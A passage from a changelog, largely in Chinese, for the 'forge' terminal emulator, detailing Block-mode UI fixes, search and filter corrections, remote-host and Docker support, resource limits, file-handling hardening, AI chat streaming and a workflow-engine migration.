  `Ctrl+Shift+A` 只选可见的，落在隐藏卡片上的选择会被清除；过滤期间新完成的命令在挂载时就地
  判定一次，不匹配就不会冒出来。**Show all blocks** 恢复全部（没有过滤时保持原来的
  「跳到最早的块」）。被信号停止的命令不算失败，因此不会出现在 failed 过滤里。
  逐个跳转仍由 `Ctrl+Shift+X` / 书签跳转负责，动作名相应改成 "Show only …" / "Show all blocks"。
- 折叠终于能批量操作：命令面板新增 **Collapse all blocks** / **Expand all blocks** /
  **Collapse or expand block**（后者作用于选中块，没有选中时作用于最新块）。此前折叠只存在于
  每张卡片自己的 chevron 上——TermView 根本够不着它——所以整理一段两百条命令的会话意味着
  两百次点击。折叠同时会缩小该卡片在虚拟画布上的记录高度，否则收起输出后画布尺寸不变，
  滚动条会描述一段没有内容的空间；整批折叠只做一次布局，不是每张一次。三个动作与 Undo 一样
  默认不占快捷键，可在 `[keybindings]` 中绑定。折叠状态目前不跨重启保存
  （历史格式是 rkyv，需要新的 schema，留作后续）。
- `Delete` 现在删除整个选区并且可撤销。它是 Block 里唯一会销毁命令输出记录的操作，而且很容易
  触到——任何 `Ctrl+Up` 都会进入选择模式——但此前只有清空有撤销。
  撤销槽改成带类型的单级槽，清空的路径原样不动，删除走新的按 id 归位恢复：被删的卡片回到
  它们在文档中的原位（文档顺序即 id 顺序），即使期间又跑了新命令。用 `Shift+Up` 建立的范围
  一次按键删除、一次撤销恢复。动作名相应改成 **Undo removing blocks**。
- 卡片头部不再在鼠标下抖动：快捷操作按钮组原先在 hover 时才出现，它位于 header 的
  弹性空白之后，所以每次指针划过一张卡片，右侧的时间戳/耗时/exit 徽章都会横向滑动
  按钮组的整个宽度。按钮组现在始终占位、只做淡入淡出（淡出时不可点击也不吃 Tab 焦点），
  选中提示条也移到弹性空白左侧，出现时吃掉空白而不是推动右列。时间戳、耗时和 exit 徽章
  补上了省略号，窄分屏里不再把 header 撑出 pane。卡片的输出、折叠摘要和图片现在共用一条
  与 `❯` 对齐的左边界，折叠不再让文字横跳。
- 跨块搜索（`Ctrl+Shift+G`）的结果行显示 `out L482`，点进去却不落在 482 行：跳转只是
  装上正则并从上一次跳转留下的选区往前走一步，所以落点是"下一个命中"，重复激活同一行
  还会一路向后走。结果行现在带着自己在该 surface 中的命中序号（按命中数计，不是按行数：
  一行里的三个命中会让 VTE 的游标走三步），跳转从清空的选区开始按序号定位，步数有上限，
  因此同一行重复激活总是落在同一处。超过 4096 次原生步进或中途找不到完整 occurrence
  时会拒绝高亮，不再悄悄落到更早的错误命中。
- Block 过滤的几何与状态现在保持同一个真相：高度为零的隐藏卡片不会被视口索引重新算作
  一像素，也不会被虚拟化回写出占位高度或画出失败标记；前缀和中间的连续隐藏卡片都不再
  推偏像素→卡片映射。在 **Show only bookmarked blocks** 中通过右键或快捷键移除书签会立即
  隐藏该卡片、清理隐藏选择并重算布局，而不是留在已不满足过滤条件的流里。
- 在块内拖选文本（复制用的那个手势）之后，键盘焦点会留在那张卡片上——从那一刻起
  所有 Block 快捷键都失效：方向键、`PageUp/PageDown`、`Home/End`、`Delete`、书签跳转、
  过滤快捷键全部没反应，因为整个键面只挂在实时 VTE 一个控件上，而
  `stranded_focus_key_recovers` 恰恰把这些键排除在"打字才交还焦点"之外。同一个处理器
  现在挂两处：实时 VTE 一份，pane root 一份，后者只在焦点确实落在本 pane 的卡片上
  （不是实时终端、不是文本输入框、不是弹出菜单）时才接管。有选中块时
  `Enter`/`Ctrl+Enter`/`Delete`/`Escape` 归选择所有；紧凑提示只展示当前安全的高频动作，
  没有选中块时它们保持原来的"交还焦点"含义。
- Block 模式体验一轮：卡片上一直宣传却没人实现的 `Ctrl+↵ run` 现在真的重跑选中块——
  仅限本 pane 里用户自己跑过的单行命令，提示符必须空闲，多选/background/会被截断的多行
  命令一律只回填（右键新增等价的 **Re-run Command**）；模型给出的候选仍然只能
  Insert for review。历史恢复与撤销清空重建出的卡片终于和新卡片拥有同一套右键菜单——
  三条挂载路径合并成一个 helper，不会再各自漂移。被信号停止的命令（130 SIGINT、
  141 SIGPIPE、143 SIGTERM）不再画成硬失败：中性的 `⊘ exit:N · interrupted` 卡片，
  不进滚动条失败标记、失败跳转和 Failed 过滤，原始退出码在徽章/导出/历史中完整保留，
  而 SIGSEGV/SIGABRT/SIGQUIT/SIGKILL 这类真故障仍然是红色。命令跑过约 2 秒后，顶部
  常驻运行状态条（`▶ 命令 用时` + 一键 Stop）不再要求先滚动离开底部才出现。
- Block 内的搜索与过滤修了三处会骗人的地方：每次查询前先丢掉卡片 VTE 上遗留的选区，
  否则从上一次命中之下向前搜索会对屏幕上看得见的文字报 "No matches"；卡片因 resize、
  Expand 或输出过滤被重新灌入后，find 记录的原生游标已经失效，现在会带 render stamp
  识别并就地重建整轮搜索，而不是报 No matches 或跳错位置；块内过滤框不再是键盘单向门，
  `Escape` 或再次 `Alt+Shift+F` 即可关闭并把焦点交还提示符，查询文本保留。
- 共享核心升级到 `jterm_core` `852d33d`，采用 AI origin、endpoint、credential、no-proxy
  与请求边界的最新校验，并由 core 在 Agent snapshot 公共名退休后、live session 暴露前完成
  目录 durability barrier。Forge 删除旧 pin 所需的外层同步失败门，避免 snapshot 已消费后又
  丢弃恢复出的 session。该核心固定 `jagent` `2570e5e`，Forge 的直接依赖保持同一 revision；
  provider response、stream frame、文本 action 与 native-tool JSON 均拒绝重复 object member，
  同时避免一个进程链接两份同版本但不同 source identity 的 `jagent`。
- 一条外来的 OSC 133 `D` 不再替本地命令收尾：`ssh`、`docker exec`、`tmux attach` 或
  `cat` 一份含这些字节的日志，都会让本地卡片提前结束并盖上远端命令的退出码和耗时。
  `on_command_end` 现在与 `on_command_start` 的前台判定对称——前台属于别人时拒绝该标记，
  等 shell 拿回终端后用它自己的 `D`（即真正的退出码）收尾。
- Block 卡片的四种状态不再互相覆盖：失败、hover、选中、书签曾经全部经由 `box-shadow`
  和 `background-color` 表达，文件里最后一条同优先级规则通吃——把鼠标移到失败卡片上会洗掉
  它的红色，给卡片加书签会抹掉它的选中环。书签改用独立的 `background-image` 通道，
  失败/选中与 hover 的组合各有显式规则，并有单元测试守住"新状态必须写复合规则"。
- Block 模式的三处主线程开销：完成一条命令时不再为同一个行数把整份 transcript 走第二遍
  （大输出结束到提示符回来的停顿约减半）；`Ctrl+滚轮` 缩放把一次滚轮串合并成一次控件遍历，
  被虚拟化的卡片记下目标字号、回到视口时才采用，显示器级样式表在文本没变时不再重装；
  alt-screen 期间 `Ctrl+Up` 不再选中隐藏卡片、`Delete` 不再删除它们，进入 alt-screen 会清除既有选择。

- Unified 模式现在原生显示 Kitty `a=T` 图片：分块上传保留首块 `r/c/C` 与最终块 cursor，
  nonce 行探针在滚屏、半格滚动和 rewrap 后重新定位图片，ED3/RIS/alt-screen 按可信行边界
  管理生命周期；探针成本按可见行 × 唯一 placement 列有界。Block 的图片预算也统一计入
  PNG backing 与 GTK 对象成本。Block/Unified 完成记录新增独立于 exit status 的 provenance/
  health；缺失 OSC 133 D 只在 shell 重获前台时恢复，且不虚构耗时或结束时刻。每个已接受
  的 C 现在也只关闭一次 observer lifecycle：可信 A 恢复会在 Block/Unified finalize 前发出
  unknown/degraded finish，之后的 A、后台输出与 RIS 都不能重放或伪造 finish，organism 与共享
  activity 不会再因丢失 D 而永久停在 running。
- 设置面板的 Remote Hosts 现在能**编辑**已保存的主机，不再只有添加和删除。每行新增
  铅笔按钮，用同一个对话框打开（标题与按钮变成 Edit / Save），条目就地替换，因此在
  选择器里的位置不变。对话框没有控件的字段——`ssh_args`、`session`、`remote_shell`、
  `login_shell`、`multiplex`、`deploy_artifact`——原样保留并在对话框里列出，行的副标题
  也会显示 `ssh_args`：改个名字顺手把 `-p 2222` 删掉，正是事后没人会去核对的那种改动。
  改名不再和自己撞重名检查；对话框打开期间配置被重新加载时，按名字重新定位条目，找不到
  就报错而不是悄悄新增一条。
- 远程主机现在严格按用户配置启用：缺少 `remote_hosts`、配置不可读或配置无效时都使用
  空列表，不再注入示例目标。可复制的 SSH/容器写法只保留在示例配置与用户指南中，避免
  新安装或损坏配置在主机选择器里呈现并尝试连接并非用户添加的地址。
- 高频设置保存改为 250 ms 去抖的后台 latest-wins 队列；拖动透明度、字体缩放和 AI 面板
  宽度不再阻塞 GTK 主线程。文件监听以内容 revision 识别应用自己的写入，外部冲突与写盘
  失败继续保留内存设置并给出可操作的界面提示，窗口关闭前会提交并有界等待最后一次写入。
- 剪贴板边界现在覆盖所有 Block 复制入口：跨 VTE、选中块、输出和 Markdown 都流式写入
  32 MiB 上限，超限时整次复制原子失败；粘贴在改变选区或编辑状态前按 256 KiB 上限预检，
  队列拒绝时不会发送命令前缀或制造“已经粘贴”的假象。
- 默认字体改为系统可用的 `Monospace 14`，纯图标操作恢复键盘焦点与可访问名称，并以 GTK
  symbolic icon 取代 Nerd Font 私用区字符。八套内置主题的普通、次级和语义状态文字都经
  4.5:1 对比度校正；终端中的 ANSI 原色保持不变。
- Block 内搜索改为 150 ms 可取消去抖，并按 VTE surface 压缩命中状态；查询限制 8 KiB，
  单次最多记录 10,000 个命中、扫描 4 MiB，并以 12 ms 为 surface 间停止目标，不再为稀有查询遍历并永久复制全部历史。无结果、
  无效/零宽正则、精确计数与扫描受限都有独立状态，截断结果不会越过已知边界环绕。
- 后台持久化队列新增 512 MiB 全局 retained-byte 预算，运行中与待处理 snapshot 共同计账，
  被拒绝的替换不会丢掉已排队版本，后续成功也会清除尚未展示的旧失败。完成 Block 另有
  每 pane 128 MiB 保留预算，按实际 ANSI 输出、重复副本、VTE/控件和图片成本估算，历史
  恢复同样先预算再创建控件。每个完成 VTE 另有 1,048,576 cells / 4096 列的绝对几何上限，
  Kitty 图片每块最多 64 张并计入对象成本；VTE 几何裁剪不会再额外影响复制/导出中已捕获的文本（最多 8 MiB）。命令历史面板最多实例化最近 500 行。
- 快捷键配置现在以完整 effective map 原子校验/应用：与未修改默认组合冲突会在
  `--check-config` 中指出占用动作，显式交换或解绑后转移仍可用；GTK 已兑现 Super/Meta
  与数字小键盘数字映射。搜索、AI、远程主机和标签图标补齐可访问名称，标签过滤框恢复
  Tab 可达；调试脚本遵循 `FORGE_CONFIG`/XDG，默认隐藏绝对路径，敏感 strace 需显式授权。

#### Reliability and UX

- AI endpoint 校验与升级后的 jagent 共享传输契约对齐：Anthropic、OpenAI-compatible 和
  Ollama 都可连接明确的 `localhost`、IPv4 loopback 或 `[::1]` 明文 HTTP 服务；任何远程
  HTTP endpoint 仍会在读取凭据或发起网络请求前失败。

- 顶部栏模式下只有一个标签页时，标签不再被藏起来：标签条在该模式下始终显示，当前
  标签的标题（含 OSC 改名与 cwd）一直看得见，新建/关闭标签时顶部栏也不再改变高度与
  布局。原先 `sync_tab_bar_visibility` 用 `n_pages() > 1` 决定顶部标签条的可见性，
  单标签时整条隐藏，只剩一排图标按钮。撑开右侧控件的 spacer 仍由同一处开关，顶部栏
  模式下由标签条负责扩展，侧边栏模式下交回 spacer。

- 顶部栏模式下侧边栏的 Tabs 视图不再是空的——它现在始终列出所有标签。侧边栏镜像列表
  按每个标签按钮的 `is_visible()` 判断该行是否被过滤掉，而 GTK 的 `is_visible()` 连
  同祖先一起回答：单标签时顶部标签条整条隐藏，于是所有按钮都报告"不可见"，镜像把每
  一行都当成被过滤而隐藏。改用按钮自身的 `get_visible()`（即过滤器唯一写入的那个标
  志），镜像只反映过滤结果，与标签条容器当下是否可见无关。

- 窄面板中的完成 Block 不再在两帧内容之间持续闪烁。根因：完成块的行数与高度一直按块
  完成时记录的列宽计算，而 VTE 的网格实
  际跟随分配宽度换行——面板一旦更窄，每次重挂载都会先按记录列宽申请偏矮的高度，随
  后异步 settle 按真实换行量把卡片撑高，高度往返抖动又推动外层滚动与虚拟化反复重挂
  载边界卡片，形成自持振荡。现在渲染列宽取记录宽度与实际分配宽度的较小值（面板更宽
  时仍按记录宽度保留原始换行），输出 VTE 记住上次渲染的几何（列宽、行数上限、展开态、
  过滤文本代），几何未变的重挂载不再重新喂字节；宽度变化也会触发已有的整批 re-fit
  （原先只有高度变化会触发），命令行 VTE 在窄面板下同样按换行后的行数申请高度。

- 配置文件因为权限被拒绝时不再是一场无声的回退。forge 要求配置文件的父目录不能被组或其他人
  写（umask 0002 下手工建出来的 `~/.config/forge` 正好是 775），此前这种情况只写一行
  `log::warn!` 就退回内置默认值——主题、快捷键、`[[remote_hosts]]` 全部失效，界面上没有任何
  迹象，`--doctor` 里的 `remote hosts: none configured` 还标着 `(ok)`。现在：窗口启动时弹出
  一条不自动消失的 toast 说明配置未加载及原因；不可读、非 UTF-8、TOML 语法错误与
  语义错误现在走同一条可见失败路径，语法错误给出脱敏后的行列号与
  `forge --check-config <path>` 操作提示；权限错误直接给出可执行的补救命令
  （`run: chmod g-w,o-w <目录>`）；`--doctor` 在配置未加载时把远程主机一行标为
  `unknown: the configuration file was not loaded (warning)`，不再假装配置里什么都没有。
- `--doctor` 的远程主机检查按 transport 分别判断：ssh 目标看 `ssh`，`docker = true` 的目标看
  `docker`，此前无论目标是什么都只报告 ssh 是否可用。

- 精确锁定的共享 core 尚未发布本轮安全修复时，forge 现在通过可独立构建的本地兼容层
  先行补齐边界：后台 `curl`/`git`/`sh`/`notify-send` 与 Flatpak bridge 不再从空或
  相对 `PATH` 执行项目内同名程序；AI、jsh 检查与探测子进程均有输出、超时、进程组
  终止和继承管道回收上限；凭据、会话快照、命令历史、执行日志及 installer cache
  统一拒绝软链接、FIFO、设备、硬链接和不可信父目录替换。OSC 标题/cwd/session、
  Kitty 分块槽位、Notebook fence、快捷键和不可见 Unicode 也在解析前应用明确预算。
- Block PTY 输入改为容量 64、单消息 256 KiB 的非阻塞有界队列；命令正文与提交回车
  作为一个原子消息入队，队列饱和或关闭时不会发送可执行前缀，也不会让 Agent、纠错
  或命令面板误以为命令已成功插入/执行。所有失败只报告字节数，不把命令内容写入日志。
- Block PTY 创建失败不再触发 panic 或留下半提交的界面状态：首标签在提交
  session/connection 编号前完成构造，失败时显示 toast 并降级到 VTE；分屏采用
  prepare/commit 边界；会话恢复先在占位树中准备全部 pane，任一失败便清理临时
  PTY 并保留可用的单 pane 标签。
- 旧的 `agent_auto_approve_readonly` 配置与环境变量现仅为兼容而解析，运行时恒为
  关闭；Shell Agent 的每条命令都必须经过明确人工审批，设置界面会标示该开关已退役。
- 配置、备份、锁文件与窗口快照现在统一通过有界、非阻塞、禁止跟随软链接的文件
  描述符读取，并校验 regular file、当前用户属主及单一硬链接；FIFO、设备、超大文件、
  软/硬链接锁会立即拒绝，不再卡住启动或把无关文件 `chmod 0600`。配置锁同时持有受
  保护父目录锁，锁文件名被替换也不能绕过；不可读 primary backup 会继续尝试有效的
  secondary backup，写端也不能发布超过自身读取预算的配置。
- 窗口恢复在创建任何 PTY 前限制为 32 个标签、每标签 16 个 pane、总计 64 个 pane；
  标签名、cwd、session id 与可恢复 argv 也分别应用字段、元素数、原始总字节及 shell
  引用后命令行预算；快照读写、claim、legacy 迁移与发布均绑定到验证后的目录描述符，
  使用 no-replace rename，父路径被替换也不能重定向写入或覆盖另一个窗口的状态；新的
  active 文件还记录进程 start-time token，PID 被复用时不会把陈旧快照误判成仍由当前进程持有。
- Block history 现在严格识别截断/未知 frame，限制单记录、记录数、压缩前后总字节、解码
  时间和目录扫描量；跨进程保存持有不可被锁文件替换绕过的目录锁，磁盘版本不匹配的陈旧 writer
  会拒绝写入并要求重载，不再猜测合并而复活已删除历史；任何损坏的旧文件都不会被下一次保存覆盖。GTK 线程在复制历史
  前即执行相同预算，回滚的未显示 pane 不会在 Drop 时写入历史。
- Shell Agent 快照恢复会先原子排他 claim 并单次消费，两个进程不能恢复并审批同一 proposal；
  无效快照会保留隔离证据，重复/耗尽 ProposalId、错序 observation 与不一致 approval state
  均被拒绝。命令纠错的本地探测拥有真实子进程 deadline、取消 kill、输出/PATH/候选预算，
  且运行在独立进程组，成功、失败、取消与超时都会清理继承 stdout 的后台孙进程并回收 reader；
  展示卡 generation 只能消费一次，避免迟到结果或双击重复执行。
- 所有 review-only 命令现在限制为 256 KiB，并拒绝双向/零宽格式字符；Block 历史召回还会
  剥离终端控制字节，超限或视觉欺骗文本不会连带发出 `Ctrl+U` 清空当前提示符。会话快照中的
  可恢复 argv 应用相同视觉检查，恶意状态文件不能借隐藏字符伪装将要恢复的 SSH 参数。
- 顶部栏模式下只剩一个标签页时，右侧的 Agent、新建标签与窗口最小化/最大化/关闭按钮会整体挤到最左边、贴着 ☰ 和标签位置切换按钮，右侧留一片空白。顶部栏靠"某个子控件横向撑开"把这组按钮顶到右边缘，而这个角色由标签条的 `ScrolledWindow` 担任；单标签时标签条按设计隐藏（`sync_tab_bar_visibility`），隐藏控件不参与扩展，偏偏 `apply_tab_placement` 已经因为"顶部栏模式"把备用 spacer 的 `hexpand` 关掉了——两处各自看一半状态，于是没有任何子控件扩展。spacer 的开关改由 `sync_tab_bar_visibility` 独占（它是唯一知道标签条最终可见性的地方），标签条真正可见时才让位。新建/关闭标签、会话恢复与侧栏↔顶部栏切换都经过该函数，因此 1↔多标签来回切换时按钮位置保持钉在右侧。

- 桌面集成安装后应用列表里没有 forge 图标：三处成因已分别修复。其一，条目里的 `Exec=forge` / `TryExec=forge` 依赖 `PATH`，而桌面会话的 `PATH` 在登录时固定，默认安装位置 `~/.local/bin` 常常不在其中——`TryExec` 失败会让条目整个从应用列表里消失；`scripts/install.sh` 与发行包的 `install-release.sh` 现在把这两行改写成二进制绝对路径（`/usr/bin` 等系统 bin 目录仍保持相对形式以便重定位）。其二，安装脚本从不刷新桌面缓存，新条目与新图标要等下次登录才可见，陈旧的 `icon-theme.cache` 甚至会一直盖住刚装进去的图标；现在安装与卸载都会校验条目并刷新 `update-desktop-database` 和 `gtk-update-icon-cache`（`DESTDIR` 打包时跳过，且这些缓存以放宽的 umask 生成，避免 `sudo --prefix /usr` 装出别的用户读不到的 `0600` 缓存）。其三，`StartupWMClass` 写的是 application ID，而 GTK4 的 X11 `WM_CLASS` 取自程序名（实测为 `forge`），X11 会话下窗口因此无法与条目关联，dock 里会多出一个没有图标的重复项；现已改为 `forge`，Wayland 侧仍按 app_id 匹配不受影响。
- 安装脚本现在会提示 `PATH` 问题：目标 bin 目录不在 `PATH` 中，或 `PATH` 上已有另一份 forge（例如旧的 `cargo install` 副本）会遮蔽刚装好的二进制。

- Block 模式短输出的伪滚动条与行数不一致：同一条 `ls` 有时完整显示、有时只剩末尾两行且带块内滚动条，成因有二并已分别修复。其一，VTE 会按**实际分配的内容高度**重新推导网格行数，而 CSS 边框/内边距的记账差异可能让分配高度比 `行数 × 行高` 少几个像素——网格因此少一行，快照首行被挤进 scrollback，本可完整显示的输出多出滚动条；现在所有 finished VTE 的高度请求都带一个小于一行的像素余量（`finished_vte_height_px`），网格行数不再因像素记账掉行。其二，`feed()` 是异步的，负载下（如另一标签页在流式输出，VTE 的处理调度器为全进程共享）固定两次 idle 的定稿测量会落在喂入中途，把网格缩到当时恰好渲染的行数并永久卡在底部锚定；定稿现在改为确定性完成信号——轮询到快照的最后一行确实已渲染（封顶 2 秒后兜底）才测量收拢，封顶前的截断快照则每拍重申顶部锚定直到缓冲溢出或尾行可见。附带一个需要显示环境的忽略态回归测试（`diag_short_ls_block_geometry`），在真实 GTK 分配下断言 6 行输出恰为 6 行网格、无滚动条、顶部锚定，长输出保留视口滚动。

### Added

- `[[remote_hosts]]` 新增 `deploy_artifact`：指定一份本机构建的 jsh 交给 `deploy` 推送，
  代替去取已发布的 release。这是在"本机 jsh 版本还没发 release"或者离线时唯一能真正部署的
  方式——否则部署会先连不上发布地址，再静默降级成 shell 集成（Block 还在，jsh 的补全没了）。
  必须是绝对路径：相对路径会相对标签页启动目录解析，`-` 开头会被 launcher 当成选项，两种都
  直接拒绝该主机而不是悄悄忽略。`--check-config` 会警告文件不存在、或写了它却没开 `deploy`。
- `[[remote_hosts]]` 新增 `docker = true`：`host` 改为一个**正在运行的**容器名，标签页
  经 `docker exec` 而不是 ssh 连接，`user` 变成容器内用户（`-u` / 部署时的
  `--docker-user`），`deploy` 照常决定要不要把 jsh 送进去（送进去的一路已端到端验证：
  补全、菜单、OSC 133 块标记、窗口 resize 与本地一致）。共享库
  `jterm_core::jsh_remote` 和 `jsh-remote.sh` 早就支持 `--docker`，只有 forge 这一侧
  把它硬编码成了 `false`，因此配置里根本写不出容器目标。`ssh_args`、`multiplex`、
  `login_shell` 对容器无意义，写了会给出警告并忽略，而不是让主机加载失败。
- Block 模式运行中命令的体验改进（针对 claude 等长时流式 TUI）：
  - **运行中可框选文本**：在 live 终端面上拖选时，PTY 字节流被暂存（选区在屏上期间一直暂存，复制/输入/点击别处或清除选区即恢复，上限 2 MiB；早先的“松手后最多 5 秒宽限”已被取消——宽限一到，codex 的下一帧重绘就会在复制前冲掉选区），高频重绘不再瞬间冲掉选区；Shift+拖选在开启鼠标上报的应用里同样受保护。暂存生效时左下角显示 "Output paused — selection" 徽标，消除"卡住了"的错觉。
  - **运行中可回看输出**：滚轮在 live 终端面上优先滚动当前命令自己的回滚缓冲，滚到顶/底才交给外层 Block 历史（此前 VTE 吞掉滚轮且新输出会把视图拽回底部，运行中的早期输出实际不可达）；右侧出现细滚动条（overlay 覆盖式，出现/消失不改变列宽、不触发 SIGWINCH），跳底按钮同时归位内外两层滚动。空闲提示符上的滚轮现在可靠地滚动 Block 历史。
  - **运行中可搜索**：Ctrl+Shift+F 现在把正在运行命令的已产生输出纳入匹配（排在所有完成 Block 之后），VTE 原生高亮并支持 Next/Prev 跨面步进；关闭搜索一并清除 live 面高亮。
  - **sticky 运行头更实用**：向上翻历史时的运行中头部新增 Stop 按钮（一键发送 Ctrl+C，无需先找回终端焦点），耗时超过一小时显示 `1h04m` 格式。

- AI 聊天面板流式回复（`ai_stream` / `FORGE_AI_STREAM`，默认开启）：回答在生成过程中逐段显示在会话里，三个 provider（Anthropic、OpenAI-compatible、Ollama）均支持；完成时以 provider 返回的完整文本替换进行中的消息并原样落库，保存的会话与关闭流式时完全一致（包括 `ai_max_tokens` 截断提示）。中途出错时已显示的部分内容保持可见，错误照常提示并可 Retry；Stop 与关窗仍会中断流式 curl。流式期间切换 chat 不会把片段写进别的会话，切回后已收到的部分回复会完整重现。仅聊天面板流式；Shell Agent、命令生成与纠错等严格 JSON 表面继续等待完整回复。开关同时提供于 Settings（Stream Chat Responses）。

- Kitty 图形协议（对齐 anvil 的最小子集）：Block 模式解码 APC `G` 序列（`kitten icat`、matplotlib kitty 后端等的内联图片），把 PNG（`f=100`）与原始 RGBA/RGB（`f=32`/`f=24`）的 base64 直传载荷（含 `m=1`/`m=0` 分块）渲染为完成 Block 内文字输出下方的 GTK Picture，折叠按钮把图片与文字一并收起，纯图片命令也保留可折叠的 Block；此前这些序列被转发给没有图形协议的 libvte 而被静默丢弃。内存上限与 anvil 完全一致：单图编码 16 MB、单 Block 解码合计 16 MB、边长至多 16384，超限静默丢弃；文件/共享内存传输与 `a=d`/`a=p` 动作不支持。与 anvil 不同的是带 `i=`/`I=` 标识的命令会按 ember（家族参考应答实现）的语义在 PTY 上收到 `OK`/`EINVAL`/`ENOTSUP` 应答并遵守 `q=` 静默级别，`a=q` 探测会被校验后应答，因此 `kitten icat` 不再因等待应答而超时。图片仅在本次会话内展示，不写入 Block 历史，会话恢复后自然省略。
- OSC 9 / OSC 777 桌面通知：终端内程序（含 SSH 远端）可通过 `ESC ] 9 ; 正文 BEL` 或 `ESC ] 777 ; notify ; 标题 ; 正文` 请求桌面通知，由 `notify-send` 以 forge 身份发出（缺标题时回退为应用名）。文本在共享解析器中去除控制字符并截断至 256 字符，空通知不发；由于序列源自 PTY 内部，进程派生受应用级速率限制——每批至多一条、距上一条不足 2 秒的一律丢弃。
- 一键安装/更新配套 shell `jsh`：命令面板的 **Install or update jsh** 在独立标签页里运行安装脚本（标签页即进度界面，可 Ctrl+C 中断，结束后等待 Enter 再关闭）；缺少 jsh 或有新版本时顶栏下方出现可忽略的提示条。安装脚本来自 jsh 仓库并随二进制内嵌，校验和、原子替换、回滚与「`PATH` 上的 `jsh` 是同名其他程序」的提示都由它统一处理。更新检查在后台线程进行、从不自动安装，检查频率由 `jsh_update_check`（`startup` / `daily`（默认）/ `never`）控制，缓存与同机其他 jterm 共享。

- Shell Agent 会话进行中可用 **Attach selected Block** 附加或替换当前选中的 finished Block 作为不可信上下文，不再局限于开卡瞬间的一次性捕获。
- Agent 请求现在附带有界的 git 元数据（branch、dirty、ahead/behind），与 cwd/shell/OS 一样仅作为不可信 user-role 数据发送，帮助模型贴合仓库状态提出命令。
- Bash、zsh、fish 与 PowerShell 的内置 CLI 补全生成（`--generate-completion`）。
- 顶栏、标签栏与文件导航的完整键盘焦点链、语义化无障碍标签，以及 Enter/Space 标签激活。
- Project licensing under `MIT OR Apache-2.0`, including canonical license texts, Cargo/AppStream metadata, inbound-contribution terms, and license files in release artifacts.
- Reproducible GNOME 50 Flatpak packaging, stable desktop application ID, AppStream metadata, scalable/raster icons, checksummed CI bundles, and X11/Wayland VTE/Block smoke tests.
- A Flatpak host-command bridge so shells, SSH, Git probes, AI curl requests, and desktop notifications operate on the host instead of the application sandbox.
- Packaged OSC 133/7 shell integration for bash, zsh, fish, and PowerShell, also printable through `--shell-integration`.
- Headless JSON diagnostics, config initialization and backup restore, cwd/argv launch overrides, backend override, no-restore, and isolated safe mode.
- Metadata-only bounded JSONL command history shared by Block and VTE palettes.
- One fuzzy command palette spanning actions, history, YAML/TOML workflows, and a review-first natural-language command entry.
- Installed YAML workflow examples and multi-directory workflow precedence with both `{name}` and `{{name}}` placeholders.
- Executable `.jtnb.md` notebooks with per-cell/Run All execution, separate stdout/stderr, bounded output, and process-group cancellation.
- Provider-neutral AI for Anthropic, OpenAI-compatible endpoints, and Ollama, plus natural-language command generation and a native Block-bound Shell Agent. Its bounded multi-turn UI strictly parses JSON proposals, permits edit/reject/per-command approval, flags recognizable destructive patterns, feeds completed command results back to the model, and supports cancellation.
- Settings can now accept and replace the AI API key directly while storing it atomically in a separate owner-only credential file instead of `config.toml`.
- A searchable per-window AI Chats library with automatic titles, selection, rename, archive/unarchive, confirmed deletion, and durable per-chat drafts and provider-bound selected-block context.
- Foreground-process discovery and close confirmation across Block/VTE panes, split tabs, batch tab closure, zoomed layouts, and whole windows.
- Privacy-preserving `forge-support-bundle` diagnostics plus richer doctor checks for config permissions/backups/locks, provider readiness, workflows, Notebook assets, history, display, and remote tooling.
- Review-only workflow examples for interactive rebase, SSH port forwarding, Docker log streaming, and signaling a process by listening port.
- Deterministic relocatable Linux release archives with SHA-256 checksums, a user-local bundle installer, tag-driven release publishing, and Nix package/app/check outputs.

### Changed

- workflow 子系统（TOML/YAML「保存的带参命令」库：发现、有界读取、两种格式的解析、校验、模板引擎与参数填写模型）迁移到共享库 `jterm_core::workflows` 并删除本地副本：`src/workflows.rs` 从 801 行缩到 288 行的策略 shim，`src/` 合计 +532 / −885（另涉及 `ui/dialogs.rs`、`ui/command_palette.rs`、`palette.rs`、`cli.rs`）。四个终端此前各自维护同一套引擎（anvil 772+144+248、forge 801、ember 867+284、frost 827+316 行），而且**读的是同一批目录里的同一批文件**——所以「哪个终端肯加载这份文件」的差异，等价于「同一个文件在不同终端里含义不同」。核心模块（rev `790d06a`）为 3185 行、73 个用例。forge 这边保留的只有真正属于它的四项决定：目录段 `forge`、由它派生的 `FORGE_WORKFLOW_DIR`、XDG 后端（glib，而不是 `dirs` crate）和列表顺序（按名称字母序），外加源码树 tier——`env!("CARGO_MANIFEST_DIR")` 在编译期相对**正在编译的 crate** 展开，放进 core 会让四个应用一起指向 `jterm_core/scripts/workflows`。

  **本轮最大的用户可见变化，且四个终端共有：文件里没有声明 `default` 的参数不能再留空。** 留空（或只填空白）时插入被拒绝并报 `missing values: <名字>`，而不是把空字符串替换进模板——`kill -9 {pid}` 在 Pid 一栏没填时不会再往提示符里插入 `kill -9 `。参数对话框在按下 Insert 之前就用 “Still needs a value: …” 列出仍然空着的行。声明了 `default` 的参数（包括 `default = ""`）依旧可以渲染成空：**「空值有没有意义」由文件说了算**——把一个有默认值的字段清空仍是一次有意的空值，把一个没有默认值的字段清空则是缺值。这条守卫 anvil、ember、frost 三家都写了单元测试，四家都失效：每个界面在打开对话框时把每个声明的参数预填成 `""`，`render()` 里的判断因此永远够不到。现在规则同时落在 `render()`（直接检查 values map，调用方预填也绕不过去）和 `ArgsForm`（用 Unset / Supplied 两个状态在类型层面承载这个区别）。forge 甚至不可能实现过这条守卫：它的 `WorkflowArg::default` 是 `String`，「没有默认值」和「默认值是空串」是同一个值；共享 schema 用的是 `Option<String>`。

  其余行为变化：零参数 workflow 现在也走 `render()`。forge 此前在两个激活点（统一命令面板的 accept 与 workflow 面板的 pick）把 `workflow.command` 原样写进 pane，所以它自己文档里写明的 `{{ }}` 字面花括号转义在那条路径上从未生效，模板也从未经过校验——`curl -X POST -d '{{"env":"prod"}}'` 现在插入为 `-d '{"env":"prod"}'`，而不是保留双花括号。`{{ service }}`（占位符名两侧有空格）现在与 `{{service}}` 一样绑定：forge 是唯一不 trim 占位符名的副本，任何按 mustache 习惯书写的共享库在它这里都会把 `{ service }` 字面渲染进命令。`awk '{{print $1}' file` 现在原样往返：未闭合的 `{{` 此前按两字节跳过，被悄悄改写成 `awk '{print $1}' file`——一个不同的、可执行的 awk 程序。名字带首尾空格的参数声明（`name = "pid "`）此前能加载、能通过校验、匹配不到任何占位符，用户在那一行输入的内容被静默丢弃，现在整份文件拒绝。被跳过的文件终于有日志：超限、符号链接、非 UTF-8、解析失败或校验失败都会打印 `workflows: skipping <路径>: <原因>`（路径与原因都经 `safe_inline_display` 净化）；forge 